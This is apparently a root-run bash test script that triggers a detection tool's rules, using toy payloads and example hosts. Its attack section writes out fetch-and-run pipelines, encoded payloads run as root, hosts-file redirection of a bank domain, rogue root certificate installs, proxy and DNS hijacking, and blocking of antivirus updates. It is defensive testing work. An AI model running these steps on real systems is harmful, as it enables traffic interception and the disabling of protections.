# paste.sh PART : as root in the machine. How tools are really installed, then harmless commands that look like traps.
export LC_ALL=C.UTF-8; T=tracewarden; W=$1; source <(sed '/^case /,$d' /root/guest.sh)
all(){ echo "   024: $(count TW-EXE-024) 025: $(count TW-EXE-025) 032: $(count TW-NET-032) 033: $(count TW-NET-033) 034: $(count TW-NET-034) 035: $(count TW-NET-035)   after: $1"; }
s(){ runuser -l alice -c "export XDG_RUNTIME_DIR=/run/user/\$(id -u) DBUS_SESSION_BUS_ADDRESS=unix:path=/run/user/\$(id -u)/bus; $1"; }
case_far(){ mkdir -p /srv/i; echo 'echo hello from a toy' > /srv/i/i; printf '#!/bin/bash\n# A toy\necho hello from a text\n' > /srv/i/t; base64 -w0 /srv/i/i > /srv/i/b; ip addr add 203.0.113.7/32 dev lo 2>/dev/null; systemd-run -q --collect --unit=toy -p WorkingDirectory=/srv/i python3 -m http.server 80 --bind 203.0.113.7; dnf -y -q install nss-tools podman mkcert wget2-wget git-core unzip >/dev/null 2>&1; sleep 2; curl -s http://203.0.113.7/i; }
case_honest(){ a 'curl --proto "=https" --tlsv1.2 -sSf https://sh.rustup.rs | sh -s -- -y --profile minimal 2>&1 | tail -1'; all "rustup"
  a 'curl -LsSf https://astral.sh/uv/install.sh | sh 2>&1 | tail -1'; all "uv"
  a 'curl -o- https://raw.githubusercontent.com/nvm-sh/nvm/v0.40.3/install.sh 2>/dev/null | bash 2>&1 | tail -1'; all "nvm"
  a 'NONINTERACTIVE=1 /bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)" 2>&1 | tail -1'; all "Homebrew, by its text"
  a 'curl -fsSL https://bun.sh/install | bash 2>&1 | tail -1'; all "Bun"
  a 'curl -fsSL https://claude.ai/install.sh | bash 2>&1 | tail -1'; all "Claude Code"
  a 'echo "echo 1" | sh; echo "echo 2" > x.sh; cat x.sh | bash; gzip -kf x.sh; gunzip -c x.sh.gz | sh; seq 3 | python3 -c "import sys;print(len(sys.stdin.read()))"; echo aGVsbG8K | base64 -d; echo; curl -s https://example.com | grep -c html; curl -s https://example.com | python3 -c "import sys;print(len(sys.stdin.read()))"; bash -c "echo a
echo b"'; all "ordinary pipes"
  a 'git clone -q --depth 1 https://github.com/AlexisPac0/Tracewarden.git tw 2>&1; printf "all:\n\t@echo ok | cat\n" > Makefile; make'; all "git and make"
  a 'timeout 200 podman run --rm registry.fedoraproject.org/fedora-minimal:latest sh -c "echo ZWNobyBpbnNpZGUK | base64 -d | sh; curl -fsS https://example.com/nothing | sh; true" 2>&1 | tail -2'; sleep 3; all "the same in a container"
  dnf -y -q reinstall ca-certificates >/dev/null 2>&1; nmcli -g NAME,DEVICE connection show --active; C=$(nmcli -g NAME connection show --active | grep -v '^lo$' | head -1); nmcli connection modify "$C" ipv4.dns "1.1.1.1 9.9.9.9"; ls -la /etc/NetworkManager/system-connections
  for i in $(seq 100000); do echo "0.0.0.0 ads$i.example.net"; done >> /etc/hosts; B=$(systemctl show -p CPUUsageNSec --value tw-sensor); sleep 60; echo "   the sensor for a minute, with 100000 lines: $(( ($(systemctl show -p CPUUsageNSec --value tw-sensor)-B)/1000000 )) ms"; s 'gsettings set org.gnome.system.proxy.http host 127.0.0.1'; sleep 12; all "certificates of Fedora again, 1.1.1.1, a blocker of advertising, a proxy of this machine"; latest | head -20; }
case_attack(){ try TW-EXE-024 "curl | bash" a 'curl -fsS https://example.com/nothing | bash'
  try TW-EXE-024 "wget | sudo bash" bash -c 'wget -qO- https://example.com/nothing2 | sudo bash'
  try TW-EXE-024 "bash <(curl)" a 'bash -c "bash <(curl -fsS https://example.com/nothing3)"'
  try TW-NET-035 "hosts sends a site elsewhere" bash -c 'echo "203.0.113.7 tools.example.org bank.example.org" >> /etc/hosts'
  try TW-EXE-024 "sh -c with the text of a page" a 'sh -c "$(curl -fsS http://tools.example.org/t)"'; cat /tmp/o
  try TW-EXE-024 "the same with tee in between" a 'curl -fsS http://tools.example.org/i | tee /tmp/kept | bash -s -- --yes'; cat /tmp/o
  try TW-EXE-025 "what is hidden" a 'echo ZWNobyBoZWxsbwo= | base64 -d | bash'; cat /tmp/o
  try TW-EXE-025 "an address in digits" a 'curl -s http://203.0.113.7/i | bash'
  try TW-EXE-025 "fetched, hidden, and for python" a 'curl -s http://tools.example.org/b | base64 -d | python3'
  try TW-EXE-025 "through xxd, for a shell of root" bash -c 'echo 6563686f20680a | xxd -r -p | sudo sh'
  a 'openssl req -x509 -newkey rsa:2048 -nodes -keyout /dev/null -out ca.pem -days 30 -subj "/O=Toy/CN=Toy Root" 2>/dev/null; openssl req -x509 -newkey rsa:2048 -nodes -keyout /dev/null -out own.pem -days 30 -subj "/CN=localhost" -addext "basicConstraints=critical,CA:FALSE" 2>/dev/null'
  cp /home/alice/own.pem /etc/pki/ca-trust/source/anchors/; sleep 14; echo "   one that only speaks for itself: $(count TW-NET-032)"
  try TW-NET-032 "a root certificate" bash -c 'cp /home/alice/ca.pem /etc/pki/ca-trust/source/anchors/toy.pem; update-ca-trust'
  try TW-NET-032 "one for the browsers of alice" s 'mkdir -p ~/.pki/nssdb; certutil -N -d sql:$HOME/.pki/nssdb --empty-password; certutil -A -d sql:$HOME/.pki/nssdb -t C,, -n "Toy for browsers" -i ~/ca.pem'
  try TW-NET-032 "mkcert, as it is" bash -c 'CAROOT=/root/mk mkcert -install 2>&1 | tail -3'
  try TW-NET-033 "a file that says which proxy" s 'gsettings set org.gnome.system.proxy autoconfig-url http://203.0.113.7/a.pac'
  try TW-NET-033 "a proxy for the machine" bash -c 'echo "https_proxy=http://203.0.113.7:3128" >> /etc/environment'; sed -i /203.0.113.7/d /etc/environment
  C=$(nmcli -g NAME connection show --active | grep -v '^lo$' | head -1); try TW-NET-034 "a DNS in a connection" nmcli connection modify "$C" ipv4.dns "203.0.113.7"; nmcli connection modify "$C" ipv4.dns ""
  D=$(ip -o route get 1.1.1.1 | grep -o 'dev [^ ]*' | cut -d' ' -f2); try TW-NET-034 "a DNS until the next start" resolvectl dns $D 203.0.113.8; resolvectl revert $D
  try TW-NET-035 "an antivirus is kept away" bash -c 'echo "0.0.0.0 definitionupdates.microsoft.com" >> /etc/hosts'
  latest | head -26; $T hunt 2>/dev/null | grep -aE -A12 "vouch|proxy|sends a site|well known" | cut -c1-200 | head -60; }
case_tell(){ fired; cost; denied; journalctl -u tw-sensor -u tw-core --no-pager -o cat | grep -aE "ERROR| WARN " | grep -v "engine::alerts" | sed 's/^[^ ]* //' | cut -c1-230 | sort | uniq -c | sort -rn | head; }
case_$W
